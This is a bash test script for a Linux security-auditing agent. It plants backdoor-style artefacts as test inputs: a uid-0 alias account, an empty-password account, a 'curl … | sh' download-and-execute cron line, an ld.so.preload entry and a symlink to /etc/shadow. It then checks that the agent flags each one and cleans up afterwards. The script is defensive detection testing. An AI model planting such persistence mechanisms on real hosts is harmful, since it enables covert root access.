#!/usr/bin/env bash
# 安全向三题（`accounts` / `persistence` / `exposure`）与契约的真机验收。
#
# 自动化单测跑在 macOS 上，验的是**解析逻辑**；这里补上只有 Linux 才存在的部分：
#   1) 契约：`judged` / `coverage` / `limits` / `summary.unknown` 真的出现在报告里；
#   2) **假阴性防线**：非 root 读不到 `/etc/shadow` 时，整节必须是 `unknown` 而不是 `ok`，
#      而且 `verdict` 不能说“全部正常”；
#   3) 判定真的会触发：uid 0 别名 / 空口令 / `NOPASSWD: ALL` / `ld.so.preload` /
#      “下载并执行”的 cron / `0.0.0.0` 监听；
#   4) 脱敏：口令哈希与密钥正文不出现在报告里（`$6$…` 必须搜不到）。
#
# 用法（Linux，root）：
#   sudo dev/verify-investigate-security.sh [--bin <path>]
#
# 在 macOS 上用 OrbStack 跑（无需 Linux 机器）：
#   docker run --rm -v "$PWD":/w -w /w -e CARGO_TARGET_DIR=/tmp/t rust:1-bookworm bash -lc '
#     apt-get update -qq && apt-get install -y -qq jq netcat-openbsd >/dev/null &&
#     cargo build --bin wist-agentd &&
#     WIST_VERIFY_BIN=/tmp/t/debug/wist-agentd bash dev/verify-investigate-security.sh'
#
# 可覆盖 env：
#   WIST_VERIFY_BIN   二进制路径（默认 ./target/debug/wist-agentd）
#   WIST_VERIFY_ROLE  auto（默认）/ root / nonroot（脚本内部用它递归跑非 root 一轮）
#
# 退出码：0 = 全部通过；1 = 有 FAIL。
set -uo pipefail

cd "$(dirname "$0")/.." || exit 1

BIN="${WIST_VERIFY_BIN:-./target/debug/wist-agentd}"
ROLE="${WIST_VERIFY_ROLE:-auto}"

fail=0
pass() { printf 'PASS  %s\n' "$*"; }
bad() { printf 'FAIL  %s\n' "$*"; fail=1; }
skip() { printf 'SKIP  %s\n' "$*"; }
info() { printf '      %s\n' "$*"; }

if [ ! -x "$BIN" ]; then
  printf 'ENV   找不到可执行文件: %s\n' "$BIN"
  exit 1
fi

# ---- 断言工具 -------------------------------------------------------------

# assert_jq <名字> <json> <jq 表达式>
assert_jq() {
  local name=$1 json=$2 filter=$3
  if printf '%s' "$json" | jq -e "$filter" >/dev/null 2>&1; then
    pass "$name"
  else
    bad "$name"
    info "jq 断言: $filter"
    printf '%s\n' "$json" | head -c 600
    echo
  fi
}

# assert_no <名字> <文本> <不该出现的子串>
assert_no() {
  local name=$1 text=$2 needle=$3
  case "$text" in
  *"$needle"*) bad "${name}（出现了 \`$needle\`）" ;;
  *) pass "$name" ;;
  esac
}

# assert_has <名字> <文本> <应出现的子串>
assert_has() {
  local name=$1 text=$2 needle=$3
  case "$text" in
  *"$needle"*) pass "$name" ;;
  *) bad "${name}（缺少 \`$needle\`）" ;;
  esac
}

investigate() {
  "$BIN" investigate "$1" --json 2>/dev/null
}

# ---- telemetry-health（不依赖 root：验“没采到 ≠ 正常”）--------------------
telemetry_suite() {
  printf '\n== telemetry-health ==\n'
  local dir cfg out now
  dir=$(mktemp -d)
  cfg="$dir/cfg"
  mkdir -p "$cfg" "$dir/state" "$dir/spool"
  : >"$dir/source.log"
  # 最小配置：一个真实存在的源，但还没有任何 checkpoint。
  # 采集任务由网关派活折算到 `state/work.json`（`[[telemetry.logs].file_inputs]` 已废弃，配了也不会采）。
  cat >"$cfg/agentd.toml" <<CFG
schema_version = "v1"

[paths]
state_dir = "$dir/state"

[telemetry.logs]
spool_dir = "$dir/spool"
CFG
  cat >"$dir/state/work.json" <<JSON
{"schema_version":"v1","standing":[{"tasks":[{"input_id":"verify","path":"$dir/source.log","startup_position":"tail"}]}],"one_shot":[],"metrics_interval_seconds":null}
JSON

  out=$("$BIN" investigate telemetry-health --config-dir "$cfg" --json 2>/dev/null)
  assert_jq "telemetry-health 标记了 judged" "$out" '.judged == true'
  assert_jq "telemetry-health 带 boot_id（时间线锚点）" "$out" '.boot_id != null'
  assert_jq "telemetry-health 带 boot_time" "$out" '.boot_time != null'
  assert_jq "没有 checkpoint → 源是 unknown（不是 ok）" "$out" \
    '.findings[] | select(.id == "telemetry.sources") | .status == "unknown"'
  assert_no "没采到不说“全部正常”" "$out" '全部正常'

  # 写一份“刚刚提交过”的 checkpoint：同一个源必须是 ok。
  now=$(date -u +%Y-%m-%dT%H:%M:%SZ)
  mkdir -p "$dir/state/logs/file_inputs/verify"
  cat >"$dir/state/logs/file_inputs/verify/checkpoints.json" <<JSON
{"schema_version":"v1","input_id":"verify","updated_at":"$now","files":[{"file_id":"f1","path":"$dir/source.log","device_id":null,"inode":null,"fingerprint":null,"checkpoint_offset":0,"checkpoint_probe":null,"last_size":0,"last_read_at":"$now","last_commit_point_at":"$now","rotated_from_path":null}]}
JSON
  out=$("$BIN" investigate telemetry-health --config-dir "$cfg" --json 2>/dev/null)
  assert_jq "近期提交 → 源是 ok" "$out" \
    '.findings[] | select(.id == "telemetry.sources") | .status == "ok"'
  assert_jq "没有积压时 backlog 是 ok" "$out" \
    '.findings[] | select(.id == "telemetry.backlog") | .status == "ok"'

  rm -rf "$dir"
}

# ---- 注入/清理（root 一轮专用） --------------------------------------------

PRELOAD_TEST=0
# 脚本会用一份最小的 sshd_config 验 Include 语义：覆盖前先备份，结束时**恢复原文件**，
# 不能像以前那样直接 `rm -f` —— 在真机上那等于把宿主机的 sshd 配置删了。
SSHD_TEST=0
SSHD_BACKUP=""
cleanup_sshd_test() {
  [ "$SSHD_TEST" = 1 ] || return 0
  rm -f /etc/ssh/sshd_config
  if [ -n "$SSHD_BACKUP" ] && [ -f "$SSHD_BACKUP" ]; then
    mv -f "$SSHD_BACKUP" /etc/ssh/sshd_config
  fi
  SSHD_BACKUP=""
  SSHD_TEST=0
}
cleanup_state() {
  # `userdel` 会以“user is currently used by process 1”拒绝删除 uid 0 的账号
  # （pid 1 是 root，按 uid 命中）；`-f` 才能真的删掉。
  userdel -f evilempty 2>/dev/null
  userdel -f evilroot 2>/dev/null
  userdel -f evilhash 2>/dev/null
  userdel -f zwistkey 2>/dev/null
  rm -rf /home/zwistkey
  rm -f /etc/cron.d/zz-wist-verify
  rm -f /etc/systemd/system/zz-wist-verify.service
  rm -f /etc/systemd/system/multi-user.target.wants/zz-wist-verify.service
  rm -f /etc/systemd/system/zz-wist-not-enabled.service
  rm -f /etc/cron.d/zz-wist-link
  rm -rf /etc/ssh/sshd_config.d/zz-wist
  cleanup_sshd_test
  if [ "$PRELOAD_TEST" = 1 ]; then
    rm -f /etc/ld.so.preload
    PRELOAD_TEST=0
  fi
}

# ---- root 一轮 -------------------------------------------------------------

root_suite() {
  printf '\n== root ==\n'
  telemetry_suite

  # 1) accounts 基线：契约字段齐全，且不含任何口令哈希。
  local out
  out=$(investigate accounts)
  assert_jq "accounts 标记了 judged" "$out" '.judged == true'
  assert_jq "accounts 每节都带 coverage" "$out" '[.findings[] | select(.coverage == null)] | length == 0'
  assert_jq "accounts 有 limits（边界写出来）" "$out" '(.limits | length) > 0'
  assert_jq "accounts 含 passwords 节" "$out" '[.findings[].id] | index("accounts.passwords") != null'
  assert_no "accounts 不含 crypt 哈希" "$out" '$6$'

  # 2) 注入三类坏账号：uid 0 别名、空口令、带哈希的账号。
  useradd -M -o -u 0 -s /bin/bash evilroot 2>/dev/null
  useradd -M -s /bin/bash evilempty 2>/dev/null
  useradd -M -s /bin/bash evilhash 2>/dev/null
  usermod -p '' evilempty 2>/dev/null
  usermod -p '$6$abcdefgh$0123456789abcdefghijklmnopqrstuvwxyzABCDEF' evilhash 2>/dev/null

  out=$(investigate accounts)
  assert_jq "uid 0 别名 → FAIL" "$out" \
    '.findings[] | select(.id == "accounts.uids") | .status == "fail"'
  assert_jq "空口令 → FAIL" "$out" \
    '.findings[] | select(.id == "accounts.passwords") | .status == "fail"'
  assert_jq "带哈希账号只报 set、不回传哈希" "$out" \
    '.findings[] | select(.id == "accounts.passwords") | .rows[] | select(.label == "evilhash") | .value == "set"'
  assert_no "报告里仍然没有 crypt 哈希" "$out" '$6$abcdefgh'

  # 2.5) authorized_keys：一把 key 一行、`SHA256:` 指纹、来源文件与绝对时间；
  #      `touch -d` 把 mtime 拨回 30 天后，mtime 跟着变旧、ctime 变成“现在”
  #      —— 两者不一致才是“时间被回拨过”的线索（ctime 不是“不变”）。
  local zwist_pub zwist_body zwist_expected
  zwist_pub='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl zwist@verify'
  zwist_body=$(printf '%s' "$zwist_pub" | awk '{print $2}')
  zwist_expected='SHA256:+DiY3wvvV6TuJJhbpZisF/zLDA0zPMSvHdkr4UvCOqU'
  useradd -m -s /bin/bash zwistkey 2>/dev/null
  mkdir -p /home/zwistkey/.ssh
  printf '%s\n' "$zwist_pub" >>/home/zwistkey/.ssh/authorized_keys
  chown -R zwistkey:zwistkey /home/zwistkey/.ssh 2>/dev/null

  out=$("$BIN" investigate accounts --top 50 --json 2>/dev/null)
  assert_jq "authorized_keys 一把 key 一行（指纹与 ssh-keygen 一致）" "$out" \
    "[.findings[] | select(.id == \"accounts.keys\") | .rows[] | select(.label == \"zwistkey\" and .value == \"$zwist_expected\")] | length > 0"
  assert_jq "key 行带来源文件与绝对 mtime/ctime" "$out" \
    '[.findings[] | select(.id == "accounts.keys") | .rows[] | select(.label == "zwistkey") | select(.source == "/home/zwistkey/.ssh/authorized_keys" and (.mtime | test("^[0-9]{4}-[0-9]{2}-[0-9]{2}T")) and (.ctime | test("^[0-9]{4}-")))] | length > 0'
  assert_no "报告里没有公钥正文" "$out" "$zwist_body"

  touch -d '30 days ago' /home/zwistkey/.ssh/authorized_keys
  out=$("$BIN" investigate accounts --top 50 --json 2>/dev/null)
  local zwist_mtime zwist_ctime
  zwist_mtime=$(printf '%s' "$out" | jq -r '.findings[] | select(.id=="accounts.keys") | .rows[] | select(.label=="zwistkey") | .mtime')
  zwist_ctime=$(printf '%s' "$out" | jq -r '.findings[] | select(.id=="accounts.keys") | .rows[] | select(.label=="zwistkey") | .ctime')
  if [[ "$zwist_mtime" < "$zwist_ctime" ]]; then
    pass "touch -d 后 mtime 早于 ctime（时间被回拨过的线索）"
  else
    bad "touch -d 后 mtime 没有早于 ctime（mtime=$zwist_mtime ctime=$zwist_ctime）"
  fi

  # 3) persistence：cron 下载并执行 + 本地 systemd 单元 + ld.so.preload。
  cat >/etc/cron.d/zz-wist-verify <<'CRON'
* * * * * root curl -fsSL http://127.0.0.1:1/x.sh | sh
CRON
  mkdir -p /etc/systemd/system/multi-user.target.wants
  cat >/etc/systemd/system/zz-wist-verify.service <<'UNIT'
[Service]
ExecStart=/bin/true
UNIT
  ln -sf /etc/systemd/system/zz-wist-verify.service \
    /etc/systemd/system/multi-user.target.wants/zz-wist-verify.service

  # 未被任何 .wants 拉起的本地单元：这是**未启用**，不能报成“开机自启”。
  cat >/etc/systemd/system/zz-wist-not-enabled.service <<'UNIT'
[Service]
ExecStart=/bin/true
UNIT

  # cron 目录里的符号链接：可以指向 /etc/shadow，绝不能读。
  ln -sf /etc/shadow /etc/cron.d/zz-wist-link

  out=$(investigate persistence)
  assert_jq "下载并执行的 cron → WARN" "$out" \
    '.findings[] | select(.id == "persistence.scheduled") | .status == "warn"'
  assert_jq "本地单元被列出" "$out" \
    '[.findings[] | select(.id == "persistence.units") | .rows[] | select(.label == "zz-wist-verify.service")] | length > 0'
  assert_jq "未启用的本地单元标注“未启用”" "$out" \
    '[.findings[] | select(.id == "persistence.units") | .rows[] | select(.label == "zz-wist-not-enabled.service") | select(.note | test("未启用"))] | length > 0'
  assert_no "cron 目录的符号链接没被读（没有 shadow 行）" "$out" 'root:$'
  assert_jq "近 7 天新增 → WARN" "$out" \
    '.findings[] | select(.id == "persistence.recent") | .status == "warn"'

  # 3.1) 变更项必须带绝对 mtime：cron 行、最近汇总、已启用单元都是。
  # 繁忙机器上 cron/单元条目远超默认 `top`：这里拉满 `--top 50`，否则待验行会被截掉。
  out=$("$BIN" investigate persistence --top 50 --json 2>/dev/null)
  assert_jq "cron 行带来源文件与绝对 mtime" "$out" \
    '[.findings[] | select(.id == "persistence.scheduled") | .rows[] | select(.source == "/etc/cron.d/zz-wist-verify") | select(.mtime | test("^[0-9]{4}-[0-9]{2}-[0-9]{2}T"))] | length > 0'
  assert_jq "最近变更汇总行也带 mtime" "$out" \
    '[.findings[] | select(.id == "persistence.recent") | .rows[] | select(.label == "/etc/cron.d/zz-wist-verify") | select(.mtime != null)] | length > 0'
  assert_jq "已启用单元行带 mtime（启用链接的时间）" "$out" \
    '[.findings[] | select(.id == "persistence.units") | .rows[] | select(.label == "zz-wist-verify.service") | select(.mtime | test("^[0-9]{4}-[0-9]{2}-[0-9]{2}T"))] | length > 0'

  # 超过 7 天的项不能“没有时间”：touch 到 30 天前后，mtime 仍必须在。
  touch -d '30 days ago' /etc/cron.d/zz-wist-verify
  out=$("$BIN" investigate persistence --top 50 --json 2>/dev/null)
  assert_jq "超过 7 天的 cron 仍带 mtime" "$out" \
    '[.findings[] | select(.id == "persistence.scheduled") | .rows[] | select(.source == "/etc/cron.d/zz-wist-verify") | select(.mtime | test("^[0-9]{4}-"))] | length > 0'

  # 注意：ld.so.preload 会影响**之后每个进程**的加载，所以立刻删掉。
  # 用 soname（`libm.so.6`）而不是绝对路径：容器可能是 arm64，`/lib/x86_64-…` 不存在。
  PRELOAD_TEST=1
  printf 'libm.so.6\n' >/etc/ld.so.preload
  out=$(investigate persistence)
  rm -f /etc/ld.so.preload
  PRELOAD_TEST=0
  assert_jq "ld.so.preload 非空 → FAIL" "$out" \
    '.findings[] | select(.id == "persistence.hooks") | .status == "fail"'

  # 3.5) sshd 的相对 Include：`sshd_config.d/*.conf` 要按 /etc/ssh 解析，且“首个取值生效”。
  mkdir -p /etc/ssh/sshd_config.d
  SSHD_BACKUP=""
  if [ -f /etc/ssh/sshd_config ]; then
    SSHD_BACKUP=$(mktemp /tmp/wist-sshd-config.XXXXXX)
    cp -p /etc/ssh/sshd_config "$SSHD_BACKUP"
  fi
  SSHD_TEST=1
  cat >/etc/ssh/sshd_config <<'SSHD'
Include sshd_config.d/*.conf
PermitRootLogin yes
SSHD
  cat >/etc/ssh/sshd_config.d/10-hardening.conf <<'DROPIN'
PermitRootLogin no
DROPIN
  out=$(investigate accounts)
  assert_jq "相对 Include 被展开，且 drop-in 优先" "$out" \
    '[.findings[] | select(.id == "accounts.ssh") | .rows[] | select(.label == "PermitRootLogin" and .value == "no" and .note == "/etc/ssh/sshd_config.d/10-hardening.conf")] | length > 0'
  rm -f /etc/ssh/sshd_config.d/10-hardening.conf
  cleanup_sshd_test

  # 4) exposure：起一个 0.0.0.0 监听，确认它出现在证据表里，且这题明确“不做判定”。
  local listener=""
  if command -v nc >/dev/null 2>&1; then
    nc -l 18080 >/dev/null 2>&1 &
    listener=$!
    sleep 0.3
  fi
  out=$("$BIN" investigate exposure --top 50 --json 2>/dev/null)
  assert_jq "exposure 标记 judged=false（只出证据）" "$out" '.judged == false'
  assert_jq "exposure 有 limits（快照 / netns）" "$out" '(.limits | length) > 0'
  assert_no "exposure 的 verdict 不说“全部正常”" "$out" '全部正常'
  if [ -n "$listener" ]; then
    assert_jq "0.0.0.0/:: 监听被列出" "$out" \
      '[.findings[] | select(.id == "exposure.listeners") | .rows[].label | select(test("^0\\.0\\.0\\.0:18080$|^:::+18080$"))] | length > 0'
    kill "$listener" 2>/dev/null
  else
    skip "nc 不可用：跳过监听端口断言"
  fi

  # 5) 清理注入，再跑非 root 一轮（否则 uid 0 别名会让非 root 也 FAIL）。
  cleanup_state
}

# ---- 非 root 一轮 ----------------------------------------------------------

nonroot_suite() {
  printf '\n== nobody（假阴性防线）==\n'
  telemetry_suite
  local out
  out=$(investigate accounts)
  assert_jq "非 root：accounts 总状态不是 ok" "$out" \
    '.summary.overall != "ok"'
  assert_jq "非 root：passwords 节是 unknown" "$out" \
    '.findings[] | select(.id == "accounts.passwords") | .status == "unknown"'
  assert_jq "非 root：passwords 记了 denied" "$out" \
    '.findings[] | select(.id == "accounts.passwords") | .coverage.denied >= 1'
  assert_jq "非 root：summary 里 unknown 计数 > 0" "$out" '.summary.unknown > 0'
  assert_has "非 root：verdict 说“无法判定”" "$out" '无法判定'
  assert_no "非 root：verdict 不说“全部正常”" "$out" '全部正常'

  out=$(investigate exposure)
  assert_jq "非 root：exposure 仍能列端口" "$out" \
    '.findings[] | select(.id == "exposure.listeners") | (.rows | length) >= 0'
  assert_jq "非 root：exposure 标记属主不可见" "$out" \
    '.findings[] | select(.id == "exposure.listeners") | .coverage.denied >= 1'
  assert_no "非 root：exposure 不说“全部正常”" "$out" '全部正常'
}

# ---- 入口 ------------------------------------------------------------------

case "$ROLE" in
root)
  root_suite
  cleanup_state
  ;;
nonroot)
  nonroot_suite
  ;;
auto)
  if [ "$(id -u)" != 0 ]; then
    printf 'ENV   需要在 root 下运行（要读 /etc/shadow、写 cron/unit 做注入）\n'
    exit 1
  fi
  root_suite
  if command -v setpriv >/dev/null 2>&1; then
    setpriv --reuid=65534 --regid=65534 --clear-groups \
      env WIST_VERIFY_ROLE=nonroot WIST_VERIFY_BIN="$BIN" bash "$0" || fail=1
  else
    skip "setpriv 不可用：跳过非 root 一轮"
  fi
  ;;
*)
  printf 'ENV   未知 WIST_VERIFY_ROLE=%s\n' "$ROLE"
  exit 1
  ;;
esac

printf '\n'
# 非 root 一轮是**子进程**：不打印 ALL，统一由父进程汇总（否则会出现两行 ALL）。
if [ "$ROLE" != "nonroot" ]; then
  if [ "$fail" = 0 ]; then
    printf 'ALL   PASS\n'
  else
    printf 'ALL   FAIL\n'
  fi
fi
exit "$fail"
